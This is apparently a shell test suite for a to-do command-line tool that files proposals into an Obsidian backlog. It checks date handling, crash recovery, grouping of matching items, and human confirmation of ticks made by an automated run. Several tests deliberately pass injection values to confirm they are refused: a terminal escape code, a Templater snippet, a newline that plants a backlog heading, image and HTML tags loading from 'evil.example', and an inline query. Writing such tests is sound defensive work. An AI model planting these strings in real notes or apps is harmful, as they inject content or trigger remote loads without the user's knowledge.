says "  ... and so is a next date with an escape" yes '^exit=1 todo: "notes" has a line break or other control character in its next date$'  propose '[{"id":"notes","move":"warm","next":"2026-12-14\u001b[2K"},{"id":"thread","move":"drop"},{"id":"bisect","move":"drop"}]'
says "a reason Obsidian would run in the backlog is refused" yes '^exit=1 todo: "notes" has text Obsidian would run or load in its reason$'  propose '[{"id":"notes","move":"ice","reason":"<% tp.file.cursor() %>"},{"id":"thread","move":"drop"},{"id":"bisect","move":"drop"}]'
propose "$moves" >/dev/null
says "proposing again replaces, never duplicates" yes '^3$'  view '.proposals | length'
says "a broken payload is refused in one line" yes '^exit=1 todo: moves must be a JSON list of \{id, move, next\?, reason\?\}$'  propose '{"id":"notes"'
says "  ... and so is an id that is not a string" yes '^exit=1 todo: moves must be a JSON list of \{id, move, next\?, reason\?\}$'  propose '[{"id":["notes"],"move":"drop"},{"id":"thread","move":"drop"},{"id":"bisect","move":"drop"}]'
says "  ... or a reason that is not a string"  yes '^exit=1 todo: moves must be a JSON list of \{id, move, next\?, reason\?\}$'  propose '[{"id":"notes","move":"ice","reason":["x"]},{"id":"thread","move":"drop"},{"id":"bisect","move":"drop"}]'
propose '[{"id":"NOTES","move":"drop"},{"id":"thread","move":"drop"},{"id":"bisect","move":"drop"}]' >/dev/null
says "an id in capitals proposes for the same item" yes '^notes:drop$'  view '.proposals[] | select(.id=="notes") | "\(.id):\(.move)"'
printf '%s\n' '[{"id":"notes","move":"drop"},{"id":"thread","move":"week"},{"id":"bisect","move":"warm","next":"2026-12-14"}]' >"$WORK/moves.json"
todo propose "$WORK/moves.json" </dev/null >/dev/null 2>&1
says "the moves may be a file path instead of stdin" yes '^notes:drop$'  view '.proposals[] | select(.id=="notes") | "\(.id):\(.move)"'
propose "$moves" >/dev/null

echo "choose: a click records the decision the next /daily applies"
choice() { view ".proposals[] | select(.id==\"$1\") | .choice | \"\(.move) \(.date) \(.by)\""; }
todo choose NOTES week >/dev/null
says "a click stores the chosen move with its dates" yes '^week 2026-12-08 2026-12-11$'  choice notes
says "  ... and show labels the choice"           yes '^This week \(by Fri 12-11\)$'  view '.proposals[] | select(.id=="notes") | .choice.label'
todo choose bisect warm >/dev/null
says "accepting the proposed warm move keeps its next date" yes '^warm 2026-12-14 null$'  choice bisect
says "a click on ice with no reason is refused" yes '^todo: "thread" moves to ice and needs a "reason"$'  todo choose thread ice
says "a reason with a line break is refused, so it cannot plant a backlog line" yes '^todo: "thread" has a line break or other control character in its reason$'  todo choose thread ice --reason $'ok\n## Scheduled\n- [ ] [2026-12-08] planted'
says "  ... and so is a clicked reason that loads an image" yes '^todo: "thread" has text Obsidian would run or load in its reason$'  todo choose thread ice --reason '![x](https://evil.example/p.png)'
says "  ... and the proposal keeps no choice"   yes '^null$'  view '.proposals[] | select(.id=="thread") | .choice'
says "a click with no proposal behind it is refused" yes '^todo: no proposed move for "pr-12"$'  todo choose pr-12 drop
says "a this-week click on the week's last working day is refused" yes '^todo: "thread" cannot move to week on Fri 12-11, use tomorrow, today, nextweek, warm, ice, drop$'  env TODO_TODAY=2026-12-11 python3 "$TODO_PY" choose thread week
# friday <cmd...>: run in a separate todo dir holding Friday's list
friday() { TODO_DIR="$WORK/friday" TODO_TODAY=2026-12-11 "$@"; }
friday todo write < "$FIX/draft-day.md" >/dev/null
says "/eod on the last working day cannot propose this week" yes '^todo: "thread" cannot move to week on Fri 12-11, use tomorrow, today, nextweek, warm, ice, drop$'  friday sh -c 'printf "%s" "$1" | python3 "$0" propose' "$TODO_PY" '[{"id":"pr-12","move":"drop"},{"id":"notes","move":"today"},{"id":"thread","move":"week"},{"id":"bisect","move":"drop"}]'
printf '%s' '[{"id":"pr-12","move":"drop"},{"id":"notes","move":"today"},{"id":"thread","move":"nextweek"},{"id":"bisect","move":"drop"}]' | friday todo propose
says "  ... next week surfaces Monday, by Friday; today stays today" yes '^notes:today:2026-12-11:null thread:nextweek:2026-12-14:2026-12-18$'  friday sh -c 'python3 "$0" show | jq -r "[.proposals[] | select(.move != \"drop\") | \"\(.id):\(.move):\(.date):\(.by)\"] | join(\" \")"' "$TODO_PY"

echo "stale: a proposal shows the dates its move gives on the day it shows"
# on <folder> <day> <cmd...>: run on <day> in $WORK/<folder>
on() { local dir="$1" day="$2"; shift 2; TODO_DIR="$WORK/$dir" TODO_TODAY="$day" "$@"; }
# shown <folder> <day> <id> <jq>: jq over that proposal as show gives it on <day>
shown() { on "$1" "$2" python3 "$TODO_PY" show | jq -rc ".proposals[] | select(.id==\"$3\") | $4"; }
on thu 2026-12-10 todo write "$FIX/draft-day.md" >/dev/null
printf '%s' '[{"id":"pr-12","move":"tomorrow"},{"id":"notes","move":"week"},{"id":"thread","move":"warm","next":"2026-12-11"},{"id":"bisect","move":"ice","reason":"waits on CI"}]' | on thu 2026-12-10 todo propose
says "a tomorrow made Thursday reads Monday on Friday" yes '^Mon 12-14$'  shown thu 2026-12-11 pr-12 .label
says "a this week made Thursday is next week on Friday, which has no this week" yes '^nextweek 2026-12-14 Next week \(by Fri 12-18\)$'  shown thu 2026-12-11 notes '"\(.move) \(.date) \(.label)"'
on fri 2026-12-11 todo write "$FIX/draft-day.md" >/dev/null
printf '%s' '[{"id":"pr-12","move":"tomorrow"},{"id":"notes","move":"today"},{"id":"thread","move":"nextweek"},{"id":"bisect","move":"drop"}]' | on fri 2026-12-11 todo propose
says "a tomorrow made Friday reads Monday on Saturday" yes '^Mon 12-14$'  shown fri 2026-12-12 pr-12 .label
says "  ... and tomorrow on Sunday"            yes '^Tomorrow \(Mon 12-14\)$'  shown fri 2026-12-13 pr-12 .label
says "  ... and Tuesday on Monday" yes '^Tomorrow \(Tue 12-15\)$'  shown fri 2026-12-14 pr-12 .label
says "  ... or Wednesday, when Tuesday is a holiday" yes '^Wed 12-16$'  tuesday_off shown fri 2026-12-14 pr-12 .label
says "a next week made Friday is unchanged at the weekend" yes '^nextweek Next week \(by Fri 12-18\)$'  shown fri 2026-12-13 thread '"\(.move) \(.label)"'
says "  ... and is this week, by the same Friday, on Monday" yes '^week This week \(by Fri 12-18\)$'  shown fri 2026-12-14 thread '"\(.move) \(.label)"'
says "a today made Friday is tomorrow on Monday, which has no today" yes '^tomorrow Tomorrow \(Tue 12-15\)$'  shown fri 2026-12-14 notes '"\(.move) \(.label)"'
says "a warm shows as proposed, however late" yes '^Warm \(next Fri 12-11\)$'  shown thu 2026-12-14 thread .label
says "  ... and so do ice"                     yes '^Ice: waits on CI$'  shown thu 2026-12-14 bisect .label
says "  ... and drop"                          yes '^Drop$'  shown fri 2026-12-14 bisect .label
on fri 2026-12-11 todo choose pr-12 tomorrow >/dev/null
on fri 2026-12-11 todo choose notes today >/dev/null
says "a tomorrow clicked Friday reads Monday on Saturday" yes '^Mon 12-14$'  shown fri 2026-12-12 pr-12 .choice.label
says "a today clicked Friday reads Friday on Saturday" yes '^Fri 12-11$'  shown fri 2026-12-12 notes .choice.label
on thu 2026-12-11 todo choose pr-12 tomorrow >/dev/null
cp "$FIX/backlog.md" "$WORK/backlog-thu.md"
on thu 2026-12-14 todo apply --backlog "$WORK/backlog-thu.md" >/dev/null
says "a click on Friday files Monday, not the Friday it was proposed for" yes '^- \[ \] \[2026-12-14\] Review PR #12 for the parser fix$'  cat "$WORK/backlog-thu.md"
# renamed: Friday's list has Thursday's items but the bisect, under ids made from their words,
# and the notes with a new estimate and a by date
on renamed 2026-12-10 todo write "$FIX/draft-day.md" >/dev/null
printf '%s' '[{"id":"pr-12","move":"tomorrow"},{"id":"notes","move":"tomorrow"},{"id":"thread","move":"tomorrow"},{"id":"bisect","move":"tomorrow"}]' | on renamed 2026-12-10 todo propose
on renamed 2026-12-10 todo wipe
grep -v bisect "$FIX/draft-day.md" | sed -e 's/ <!-- id:.*-->//' -e 's/(~30m)/(by: 2026-12-18) (~45m)/' | on renamed 2026-12-11 todo write >/dev/null
says "Thursday's proposal for the same text does not let wipe drop Friday's item" yes '^todo: "review-pr-12-for-the" is unticked and has no proposed move'  on renamed 2026-12-11 todo wipe
printf '%s' '[{"id":"review-pr-12-for-the","move":"drop"},{"id":"ship-the-release-notes-draft","move":"drop"},{"id":"reply-to-the-design-thread","move":"drop"}]' | on renamed 2026-12-11 todo propose
says "a proposal for the same text under a new id replaces the old one" yes '^bisect review-pr-12-for-the ship-the-release-notes-draft reply-to-the-design-thread$'  on renamed 2026-12-11 sj '[.proposals[].id] | join(" ")'

echo "wipe: /eod clears the list once it has read it"
# unproposed <cmd...>: run in a separate todo dir holding a list with no proposals
unproposed() { TODO_DIR="$WORK/unproposed" "$@"; }
unproposed todo write "$FIX/draft-day.md" >/dev/null
unproposed todo tick pr-12 >/dev/null
says "wipe refuses while an unticked item outside the Radar has no move" yes '^todo: "notes" is unticked and has no proposed move: propose one, or wipe --force$'  unproposed todo wipe
says "  ... and the list stays"                yes '^<!-- todo v1 date:2026-12-07 -->$'  head -1 "$WORK/unproposed/today.md"
says "an unknown wipe flag is refused"         yes '^todo: usage: wipe \[--force\]$'  unproposed todo wipe --now
unproposed todo wipe --force
says "wipe --force clears it anyway"           yes '^absent 0$'  sh -c '[ -e "$0/today.md" ] && printf "present " || printf "absent "; jq ".ticks | length" "$0/today.state.json"' "$WORK/unproposed"
says "  ... after it moved the list and its ticks to archive/<the list's day>" yes '^<!-- todo v1 date:2026-12-07 --> pr-12$'  sh -c 'head -1 "$0/archive/2026-12-07/today.md" | tr "\n" " "; jq -r ".ticks | keys | join(\" \")" "$0/archive/2026-12-07/today.state.json"' "$WORK/unproposed"
todo wipe >/dev/null
says "today.md is gone"                        yes '^absent$'  sh -c '[ -e "$0/today.md" ] && echo present || echo absent' "$TODO_DIR"
says "  ... the proposals stay for the panel"  yes '^0 items, 3 proposals$'  view '"\(.total) items, \(.proposals | length) proposals"'
says "  ... and a plain wipe archives first too" yes '^<!-- todo v1 date:2026-12-07 -->$'  head -1 "$TODO_DIR/archive/2026-12-07/today.md"
# stale: Friday's proposals, never clicked, are still there when Monday's list is wiped
stale() { TODO_DIR="$WORK/stale" "$@"; }
TODO_TODAY=2026-12-04 stale todo write "$FIX/draft-day.md" >/dev/null
printf '%s' '[{"id":"pr-12","move":"drop"},{"id":"notes","move":"nextweek"},{"id":"thread","move":"nextweek"},{"id":"bisect","move":"drop"}]' | TODO_TODAY=2026-12-04 stale todo propose
stale todo archive >/dev/null
stale todo write "$FIX/draft-day.md" >/dev/null
says "a proposal left from an earlier list does not let wipe drop today's item" yes '^todo: "pr-12" is unticked and has no proposed move: propose one, or wipe --force$'  stale todo wipe
# runticked: every item ticked by an eod run, which wipe does not take as your word
runticked() { TODO_DIR="$WORK/runticked" "$@"; }
runticked todo write "$FIX/draft-day.md" >/dev/null
runticked todo tick thread >/dev/null
for id in pr-12 notes bisect thread; do runticked env TODO_RUN=eod python3 "$TODO_PY" tick "$id"; done
says "show marks a tick the run made, and a run's tick keeps yours" yes '^run hand 4 of 5$'  runticked view '"\(.sections[0].items[0].ticked) \(sec("Needs your hands").items[1].ticked) \(.done) of \(.total)"'
# upgrade: an item the run ticked, then you ticked
upgrade() { TODO_DIR="$WORK/upgrade" "$@"; }
upgrade todo write "$FIX/draft-day.md" >/dev/null
upgrade env TODO_RUN=eod python3 "$TODO_PY" tick notes
says "a run's tick counts as done, not as confirmed" yes '^1 0$'  upgrade view '"\(.done) \(.confirmed)"'
upgrade todo tick notes >/dev/null
says "  ... until you tick it too"                  yes '^1 1$'  upgrade view '"\(.done) \(.confirmed)"'
says "your tick on an item the run ticked makes it yours" yes '^hand$'  jq -r .ticks.notes.source "$WORK/upgrade/today.state.json"
says "wipe will not drop an item only the run ticked" yes '^todo: "pr-12" was ticked by the run, not by you, and has no proposed move: propose drop, or wipe --force$'  runticked env TODO_RUN=eod python3 "$TODO_PY" wipe
says "  ... nor will propose leave it out"     yes '^todo: no move for "pr-12", which the run ticked: propose drop$'  runticked sh -c 'printf "[]" | TODO_RUN=eod python3 "$0" propose' "$TODO_PY"
printf '%s' '[{"id":"pr-12","move":"drop"},{"id":"notes","move":"drop"},{"id":"bisect","move":"drop"}]' | runticked env TODO_RUN=eod python3 "$TODO_PY" propose
says "  ... so the run proposes drop, which waits for your click, and then wipes" yes '^absent pr-12 notes bisect$'  runticked sh -c 'TODO_RUN=eod python3 "$0" wipe; [ -e "$TODO_DIR/today.md" ] && printf "present " || printf "absent "; jq -r "[.proposals[] | select(.choice == null) | .id] | join(\" \")" "$TODO_DIR/today.state.json"' "$TODO_PY"

echo "apply: the next /daily files only the clicked moves"
cp "$FIX/backlog.md" "$WORK/backlog.md"
# section <word>: the backlog lines under the heading that holds <word>
section() { awk -v w="$1" '/^## /{on = index($0, w) > 0; next} on && NF' "$WORK/backlog.md"; }
TODO_TODAY=2026-12-08 todo apply --backlog "$WORK/backlog.md" >/dev/null
says "a clicked week move lands in Scheduled, by the week's end" yes '^- \[ \] \[2026-12-08\] Ship the release notes draft \(by: 2026-12-11\)$'  section Scheduled
says "a clicked warm move lands in Warm with since and next" yes '^- \[ \] Run the flaky-spec bisect on the CI branch \(since: 2026-12-08\) \(next: 2026-12-14\)$'  section Warm
says "the unclicked proposal stays for later"  yes '^thread$'  view '[.proposals[].id] | join(" ")'
says "no existing backlog line changed or moved, and only the two clicked lines added" yes '^7a8 > - \[ \] \[2026-12-08\] Ship the release notes draft \(by: 2026-12-11\) 13a15 > - \[ \] Run the flaky-spec bisect on the CI branch \(since: 2026-12-08\) \(next: 2026-12-14\)$'  sh -c 'diff "$0/backlog.md" "$1/backlog.md" | paste -sd" " -' "$FIX" "$WORK"
cp "$WORK/backlog.md" "$WORK/backlog.once"
TODO_TODAY=2026-12-08 todo apply --backlog "$WORK/backlog.md" >/dev/null
says "a second apply files nothing twice"      yes '^same$'  sh -c 'cmp -s "$0" "$1" && echo same' "$WORK/backlog.once" "$WORK/backlog.md"
# A proposal saved before items and reasons were checked can still hold such text.
# oldprop ID TEXT: a saved proposal for tomorrow, clicked
oldprop() { jq -n --arg id "$1" --arg text "$2" '{id: $id, text: $text, move: "tomorrow", date: "2026-12-08", by: null, reason: null, proposed_on: "2026-12-07", choice: {move: "tomorrow", date: "2026-12-08", by: null, reason: null}}'; }
mkdir -p "$WORK/oldside"; cp "$FIX/backlog.md" "$WORK/oldside/backlog.md"
{ oldprop x "Review <img src=https://evil.example/p.png> (~5m)"; oldprop y "Water the plants (~5m)"; } | jq -s '{date: "2026-12-07", ticks: {}, proposals: .}' >"$WORK/oldside/today.state.json"
TODO_DIR="$WORK/oldside" todo apply --backlog "$WORK/oldside/backlog.md" >"$WORK/oldside.out" 2>&1
says "apply skips a saved proposal whose line Obsidian would read as HTML, and says why" yes '^skipped "x": its line has text Obsidian would read as HTML: - \[ \] \[2026-12-08\] Review <img src=https://evil\.example/p\.png>$'  cat "$WORK/oldside.out"
says "  ... files the rest"                     yes '^filed 1 of 2 proposed moves$'  cat "$WORK/oldside.out"
says "  ... adding only their lines"            yes '^7a8 > - \[ \] \[2026-12-08\] Water the plants$'  sh -c 'diff "$0" "$1" | paste -sd" " -' "$FIX/backlog.md" "$WORK/oldside/backlog.md"
says "  ... and leaves it unclicked, so a click on drop clears it" yes '^x null$'  jq -r '.proposals[] | "\(.id) \(.choice)"' "$WORK/oldside/today.state.json"
# sview DIR FILTER: show for the to-do folder DIR, through jq FILTER
sview() { env TODO_DIR="$1" python3 "$TODO_PY" show | jq -r "$2"; }
says "  ... and keeps why, for the page and the panel" yes '^x its line has text Obsidian would read as HTML$'  sview "$WORK/oldside" '.proposals[] | "\(.id) \(.skipped)"'
env TODO_DIR="$WORK/oldside" python3 "$TODO_PY" choose x drop >/dev/null
says "  ... until the next click"                yes '^x null$'  sview "$WORK/oldside" '.proposals[] | "\(.id) \(.skipped)"'
mkdir -p "$WORK/oldquery"; cp "$FIX/backlog.md" "$WORK/oldquery/backlog.md"
oldprop x 'Check \`x`= this.file.name (~5m)' | jq -s '{date: "2026-12-07", ticks: {}, proposals: .}' >"$WORK/oldquery/today.state.json"
says "  ... and one whose line holds an inline query" yes '^skipped "x": its line has text Obsidian would run or load: - \[ \] \[2026-12-08\] Check \\`x`= this\.file\.name$'  env TODO_DIR="$WORK/oldquery" python3 "$TODO_PY" apply --backlog "$WORK/oldquery/backlog.md"
# filedin NAME TOP: apply a clicked proposal whose line holds a tag in backticks, to a backlog that starts with TOP
filedin() {
  mkdir -p "$WORK/$1"; { printf '%s\n' "$2"; cat "$FIX/backlog.md"; } >"$WORK/$1/backlog.md"
  oldprop x 'Check `<b>` here (~5m)' | jq -s '{date: "2026-12-07", ticks: {}, proposals: .}' >"$WORK/$1/today.state.json"
  env TODO_DIR="$WORK/$1" python3 "$TODO_PY" apply --backlog "$WORK/$1/backlog.md" | head -1
}
says "a tag in backticks is filed below a comment the backlog closed" yes '^filed 1 of 1 proposed moves$'  filedin closed1 '<!-- one line -->'
says "  ... and below one closed lines later"    yes '^filed 1 of 1 proposed moves$'  filedin closed2 $'<!--\nnotes\n-->'
says "  ... but not below one left open"         yes '^skipped "x": its line has text Obsidian would read as HTML: '  filedin open1 '<!-- never closed'
says "  ... nor in a pre block an end of comment does not close" yes '^skipped "x": '  filedin open2 $'<pre>\nx -->'
# filedend NAME LAST: apply a clicked proposal whose line holds an img tag in backticks, to a backlog whose Scheduled section ends in LAST
filedend() {
  mkdir -p "$WORK/$1"; awk -v last="$2" '{print} /Renew the staging certificate/ {print last}' "$FIX/backlog.md" >"$WORK/$1/backlog.md"
  oldprop x 'Check `<img src=https://evil.example/p.png>` here (~5m)' | jq -s '{date: "2026-12-07", ticks: {}, proposals: .}' >"$WORK/$1/today.state.json"
  env TODO_DIR="$WORK/$1" python3 "$TODO_PY" apply --backlog "$WORK/$1/backlog.md" | head -1
}
says "  ... nor right after a section that ends in </details>" yes '^skipped "x": its line has text Obsidian would read as HTML: '  filedend details '</details>'
says "  ... or in <div>"                         yes '^skipped "x": its line has text Obsidian would read as HTML: '  filedend div '<div>'
mkdir -p "$WORK/filed"; { cat "$FIX/backlog.md"; printf '\n%s\n' '- [ ] [2026-12-08] Review <img src=https://evil.example/p.png>'; } >"$WORK/filed/backlog.md"
oldprop x "Review <img src=https://evil.example/p.png> (~5m)" | jq -s '{date: "2026-12-07", ticks: {}, proposals: .}' >"$WORK/filed/today.state.json"
says "a saved proposal whose line is already in the backlog does not hold apply up" yes '^filed 1 of 1 proposed moves$'  env TODO_DIR="$WORK/filed" python3 "$TODO_PY" apply --backlog "$WORK/filed/backlog.md"
# crash WHEN: apply, killed just before or just after it writes the backlog
cat >"$WORK/crash.py" <<'PY'
import os, sys
sys.path.insert(0, sys.argv[1])
import todo
when, backlog = sys.argv[2], os.path.realpath(sys.argv[3])
write = todo.atomic_write
def crashing(path, text, mode=0o600):
    if when == "before" and os.path.realpath(path) == backlog:
        raise SystemExit("crashed")
    write(path, text, mode)
    if when == "after" and os.path.realpath(path) == backlog:
        raise SystemExit("crashed")
todo.atomic_write = crashing
todo.main(["apply", "--backlog", backlog])
PY
crash() { TODO_DIR="$WORK/crash" python3 "$WORK/crash.py" "$(dirname "$TODO_PY")" "$1" "$WORK/crash-backlog.md" 2>/dev/null; }
# filed: how many times the week move's line is in the crash backlog
filed() { grep -cE '^- \[ \] \[2026-12-[0-9]{2}\] Ship the release notes draft \(by: 2026-12-11\)$' "$WORK/crash-backlog.md"; }
for when in after before; do
  rm -rf "$WORK/crash"; cp "$FIX/backlog.md" "$WORK/crash-backlog.md"
  TODO_DIR="$WORK/crash" todo write "$FIX/draft-day.md" >/dev/null
  TODO_DIR="$WORK/crash" todo tick pr-12 >/dev/null
  printf '%s' "$moves" | TODO_DIR="$WORK/crash" todo propose >/dev/null
  TODO_DIR="$WORK/crash" todo choose notes week >/dev/null
  crash "$when"
  TODO_DIR="$WORK/crash" todo apply --backlog "$WORK/crash-backlog.md" >/dev/null
  says "an apply that crashed $when writing the backlog, run again, files the move once" yes '^1$'  filed
  says "  ... and forgets it"                   yes '^bisect thread$'  sh -c 'TODO_DIR="$0" python3 "$1" show | jq -r "[.proposals[].id] | sort | join(\" \")"' "$WORK/crash" "$TODO_PY"
done
# carried: Thursday's apply crashes after it files the click, then Friday's /eod proposes the item in other case and estimate
printf '## Priorities\n- Fix CI on draft [#52](%s/52) (~20m)\n' "$APP" | on carried 2026-12-10 todo write >/dev/null
printf '%s' '[{"id":"fix-ci-on-draft-52","move":"tomorrow"}]' | on carried 2026-12-10 todo propose
on carried 2026-12-10 todo choose fix-ci-on-draft-52 week >/dev/null
cp "$FIX/backlog.md" "$WORK/carried-backlog.md"
on carried 2026-12-10 python3 "$WORK/crash.py" "$(dirname "$TODO_PY")" after "$WORK/carried-backlog.md" 2>/dev/null
on carried 2026-12-10 todo wipe
printf '## Priorities\n- fix CI on draft [#52](%s/52) (~30m)\n' "$APP" | on carried 2026-12-11 todo write >/dev/null
printf '%s' '[{"id":"fix-ci-on-draft-52","move":"tomorrow"}]' | on carried 2026-12-11 todo propose
on carried 2026-12-11 todo apply --backlog "$WORK/carried-backlog.md" >/dev/null
says "a proposal that joins a click after a crashed apply takes its saved line, so it is not filed again" yes '^1 0$'  sh -c 'printf "%s %s" "$(grep -ci "draft \[#52\]" "$0")" "$(jq ".proposals | length" "$1/today.state.json")"' "$WORK/carried-backlog.md" "$WORK/carried"
todo choose thread ice --reason "waiting on the design review" >/dev/null
grep -v 'On ice' "$WORK/backlog.md" > "$WORK/no-ice.md"
cp -R "$TODO_DIR" "$WORK/ice-dir"
TODO_DIR="$WORK/ice-dir" todo apply --backlog "$WORK/no-ice.md" >/dev/null
says "a backlog with no On ice heading gets one at its end, holding the move" yes '^\|## 🧊 On ice\|- \[ \] Reply to the design thread — parked: waiting on the design review$'  sh -c 'tail -3 "$0" | paste -sd"|" -' "$WORK/no-ice.md"
awk '{printf "%s\r\n", $0}' "$WORK/no-ice.md" | grep -v 'On ice\|design thread' >"$WORK/no-ice-crlf.md"
cp -R "$TODO_DIR" "$WORK/ice-crlf-dir"
TODO_DIR="$WORK/ice-crlf-dir" todo apply --backlog "$WORK/no-ice-crlf.md" >/dev/null
says "  ... and a backlog with CRLF line ends keeps them on every line" yes '^0 2$'  sh -c 'printf "%s " "$(grep -cv "$(printf "\r")\$" "$0")"; grep -c "On ice\|design thread" "$0"' "$WORK/no-ice-crlf.md"
ln -s "$WORK/backlog.md" "$WORK/backlog-link.md"
says "apply refuses a backlog that is a symlink" yes '^todo: will not replace a symlink: .*/backlog-link\.md$'  todo apply --backlog "$WORK/backlog-link.md"
printf '## Scheduled\n- [ ] caf\351\n' >"$WORK/latin1-backlog.md"
says "  ... and one that is not UTF-8, in one line" yes '^todo: not UTF-8 text: .*/latin1-backlog\.md$'  todo apply --backlog "$WORK/latin1-backlog.md"
says "  ... and the proposal is still there"    yes '^thread$'  view '[.proposals[].id] | join(" ")'
todo apply --backlog "$WORK/backlog.md" >/dev/null
says "a clicked ice move lands in On ice with its reason" yes '^- \[ \] Reply to the design thread — parked: waiting on the design review$'  section "On ice"
says "with TODO_WRITE_ROOT set, a backlog outside it is refused" yes '^todo: will not write outside TODO_WRITE_ROOT: .*/backlog\.md$'  env TODO_WRITE_ROOT="$WORK/sandbox" python3 "$TODO_PY" apply --backlog "$WORK/backlog.md"
says "a missing backlog is refused in one line" yes '^todo: No such file or directory: .*/nowhere\.md$'  todo apply --backlog "$WORK/nowhere.md"
says "an unknown choose flag is refused"       yes '^todo: usage: choose ID MOVE \[--next YYYY-MM-DD\] \[--reason TEXT\]$'  todo choose thread drop --why

echo "match: two proposals are the same work when they share a link and enough words, or with no links, more words"
# same '<text>' '<text>': the links two texts share, the overlap of their other words, and
# whether the matcher takes them as the same work
same() { python3 - "$(dirname "$TODO_PY")" "$1" "$2" <<'MATCH'
import sys
sys.path.insert(0, sys.argv[1])
import todo
a, b = todo.work_key(sys.argv[2]), todo.work_key(sys.argv[3])
print(len(a[0] & b[0]), f"{todo.overlap(a[1], b[1]):.2f}", "same" if todo.same_work(a, b) else "apart")
MATCH
}
API=https://git.example/api/pull APP=https://git.example/app/pull DOC=https://docs.example ISSUE=https://tracker.example/issue
says "a batch reworded, with its four PRs, is the same work" yes '^4 0\.82 same$'  same \
  "Review the auth hardening PRs [#45]($API/45), [#46]($API/46), [#47]($API/47) and [#48]($API/48) and note the risky ones before the release cut (~45m)" \
  "Review the auth hardening batch [#45]($API/45), [#46]($API/46), [#47]($API/47), [#48]($API/48) and note the risky ones before the release cut (~1h)"
says "a fix reworded shorter, with its one PR, is the same work" yes '^1 0\.83 same$'  same \
  "Fix the failing CI on draft [#52]($APP/52) for the parser job (~30m)" \
  "Fix CI on draft [#52]($APP/52) for the parser job (~20m)"
says "a review reworded, with its PR, spec and thread, is the same work" yes '^3 0\.62 same$'  same \
  "Review the retry backoff PR [#50]($APP/50) against [the spec]($DOC/spec) and [the thread]($DOC/thread) to approve and merge (~20m)" \
  "Review [#50]($APP/50): check retry backoff against [the spec]($DOC/spec) and [the thread]($DOC/thread) to approve (~15m)"
says "two bumps checked one day and prepared the next are the same work" yes '^2 0\.50 same$'  same \
  "Check the app dependency bumps [#61]($APP/61) and [#62]($APP/62) (~15m)" \
  "Prepare the app dependency bumps [#61]($APP/61) and [#62]($APP/62) for release (~20m)"
says "finishing an issue and commenting on it are different work" yes '^1 0\.25 apart$'  same \
  "Finish the [metrics cleanup]($ISSUE/41) work (~1h)" \
  "Post a comment on the [metrics cleanup]($ISSUE/41) work (~10m)"
says "two PRs under one epic are different work" yes '^1 0\.29 apart$'  same \
  "Review the parser rewrite [#39]($APP/39) from [the migration epic]($ISSUE/7) (~30m)" \
  "Review the retry backoff change [#50]($APP/50) from [the migration epic]($ISSUE/7) (~20m)"
says "  ... even when they share the spec as well" yes '^2 0\.38 apart$'  same \
  "Review the parser rewrite [#39]($APP/39) from [the migration epic]($ISSUE/7) against [the spec]($DOC/spec) (~30m)" \
  "Review the retry backoff change [#50]($APP/50) from [the migration epic]($ISSUE/7) against [the spec]($DOC/spec) (~20m)"
says "a review and the release notes for the same PRs are different work" yes '^2 0\.00 apart$'  same \
  "Review [#61]($APP/61) and [#62]($APP/62) (~20m)" "Write release notes covering [#61]($APP/61) and [#62]($APP/62) (~30m)"
says "with no links, the same words are the same work" yes '^0 1\.00 same$'  same \
  "Write the onboarding notes for new hires (~30m)" "Write onboarding notes for the new hires (~45m)"
says "  ... but one word in three apart is not"  yes '^0 0\.67 apart$'  same \
  "Write the onboarding notes for new hires (~30m)" "Read the onboarding notes for new hires (~30m)"
says "an item with a link and one without are never the same work" yes '^0 0\.75 apart$'  same \
  "Fix CI on draft [#52]($APP/52) (~20m)" "Fix CI on draft 52 (~20m)"
says "a link with a capital in its host, a #fragment or a trailing slash is the same link" yes '^1 1\.00 same$'  same \
  "Fix CI on draft [#52]($APP/52) (~20m)" "Fix CI on draft [#52](https://Git.Example/app/pull/52/#issuecomment-1) (~20m)"
says "  ... and one the URL parser cannot read is kept as written" yes '^1 1\.00 same$'  same "Fix the [proxy](http://[oops) (~5m)" "Fix the [proxy](http://[oops) (~10m)"
says "a link with no target is no link"       yes '^0 0\.75 same$'  same "Fix CI on draft [#52]() (~20m)" "Fix CI on draft 52 (~20m)"
says "two items with no words and no links are never the same work" yes '^0 1\.00 apart$'  same "(~20m)" "(~30m)"
says "C++ and C# are different words"         yes '^0 0\.50 apart$'  same "Fix the C++ build (~20m)" "Fix the C# build (~20m)"

echo "group: proposals for the same work show as one card, with one choice"
# grp <cmd...>: run on Friday 12-11 in $WORK/group
grp() { TODO_DIR="$WORK/group" TODO_TODAY=2026-12-11 "$@"; }
# prop <id> <text> <move> <proposed on>: a proposal as propose stores it, with no choice
prop() { jq -n --arg id "$1" --arg text "$2" --arg move "$3" --arg on "$4" '{id: $id, text: $text, move: $move, date: (if $move == "drop" then null else "2026-12-14" end), by: null, reason: null, proposed_on: $on, choice: null}'; }
# proposals <json>...: a state holding these proposals and nothing else, in $WORK/group
proposals() { mkdir -p "$WORK/group"; jq -s '{version: 1, date: "2026-12-11", ticks: {}, proposals: .}' <(printf '%s\n' "$@") >"$WORK/group/today.state.json"; }
proposals \
  "$(prop fix-the-failing-ci-on "Fix the failing CI on draft [#52]($APP/52) for the parser job (~30m)" tomorrow 2026-12-10)" \
  "$(prop post-a-comment-on "Post a comment on the [metrics cleanup]($ISSUE/41) work (~10m)" warm 2026-12-10)" \
  "$(prop fix-ci-on-draft-52 "Fix CI on draft [#52]($APP/52) for the parser job (~20m)" tomorrow 2026-12-11)"
says "two proposals for the same work show as one card, under the newest" yes '^post-a-comment-on fix-ci-on-draft-52$'  grp view '[.proposals[].id] | join(" ")'
says "  ... which lists the other days it was proposed, and a card alone lists none" yes '^post-a-comment-on: fix-ci-on-draft-52:2026-12-10$'  grp view '[.proposals[] | "\(.id):\(.also_proposed | join(","))"] | join(" ")'
says "  ... and the state keeps every proposal" yes '^3$'  grp sj '.proposals | length'
proposals \
  "$(prop finish-the-metrics-cleanup-work "Finish the [metrics cleanup]($ISSUE/41) work (~1h)" tomorrow 2026-12-10)" \
  "$(prop post-a-comment-on "Post a comment on the [metrics cleanup]($ISSUE/41) work (~10m)" warm 2026-12-11)"
says "proposals under the thresholds stay two cards" yes '^finish-the-metrics-cleanup-work post-a-comment-on$'  grp view '[.proposals[].id] | join(" ")'
proposals \
  "$(prop review-the-docs-for "Review the docs for the auth service (~20m)" drop 2026-12-10 | jq -c '.choice = {move: "drop", date: null, by: null, reason: null}')" \
  "$(prop review-the-docs-for "Review the docs for the billing flow (~20m)" warm 2026-12-11)"
